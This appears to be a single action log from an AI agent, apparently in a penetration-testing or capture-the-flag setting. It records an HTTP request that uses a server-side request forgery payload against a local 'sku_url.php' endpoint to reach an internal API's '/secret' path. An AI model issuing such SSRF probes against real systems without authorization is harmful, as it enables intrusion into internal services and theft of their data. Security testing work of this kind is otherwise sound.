# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, probe /secret or /hidden endpoint on internal API via SSRF","directly_call_identifier":"probe_internal_api_secret_endpoint","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/secret","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

